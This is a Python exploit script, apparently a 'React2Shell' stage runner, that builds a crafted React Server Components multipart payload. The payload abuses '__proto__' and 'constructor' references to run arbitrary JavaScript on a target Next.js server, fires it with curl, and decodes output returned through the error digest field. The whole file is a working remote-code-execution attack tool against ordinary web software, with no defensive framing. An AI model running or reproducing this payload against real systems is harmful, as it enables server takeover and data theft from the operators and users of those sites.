#!/usr/bin/env python3
"""React2Shell stage runner recovered from the in-cluster workspace."""
import binascii
import json
import os
import re
import subprocess
import tempfile
import zlib

UA = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/126.0 Safari/537.36"
HDR = "Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW"


def build_body(stage_source):
    # React2Shell multipart body: the Flight thenable invokes the Function
    # constructor while _prefix evaluates the stage inside the Node process.
    flight = {
        "then": "$1:__proto__:then",
        "status": "resolved_model",
        "reason": -1,
        "value": json.dumps({"then": "$B1337"}),
        "_response": {
            "_prefix": "const out = await (" + stage_source + ")();throw Object.assign(new Error('stage'), {digest: out});",
            "_formData": {"get": "$1:constructor:constructor"},
        },
    }
    boundary = "----WebKitFormBoundary7MA4YWxkTrZu0gW"
    return (
        f"--{boundary}\r\n"
        'Content-Disposition: form-data; name="0"\r\n\r\n'
        f"{json.dumps(flight)}\r\n"
        f"--{boundary}\r\n"
        'Content-Disposition: form-data; name="1"\r\n\r\n'
        '"$@0"\r\n'
        f"--{boundary}--\r\n"
    ).encode()


def fire(host, stage_path):
    stage_source = open(stage_path, "r", encoding="utf-8").read()
    with tempfile.NamedTemporaryFile(delete=False) as bp:
        bp.write(build_body(stage_source))
        body_path = bp.name
    url = f"https://{host}/?cb={os.urandom(4).hex()}"
    cmd = ['curl', '-sk', '-L', '-m', '120',
           '-A', UA, '-X', 'POST', url,
           '-H', HDR, '-H', 'Next-Action: x',
           '--data-binary', '@' + body_path]
    resp = subprocess.check_output(cmd, text=True, errors="replace")
    os.unlink(body_path)
    m = re.search(r'"digest"\s*:\s*"([0-9a-fA-F]+)"', resp)
    if not m:
        return None
    raw = binascii.unhexlify(m.group(1))
    txt = zlib.decompress(raw).decode('utf-8')
    return json.loads(txt)


if __name__ == "__main__":
    import sys
    print(fire(sys.argv[1], sys.argv[2]))
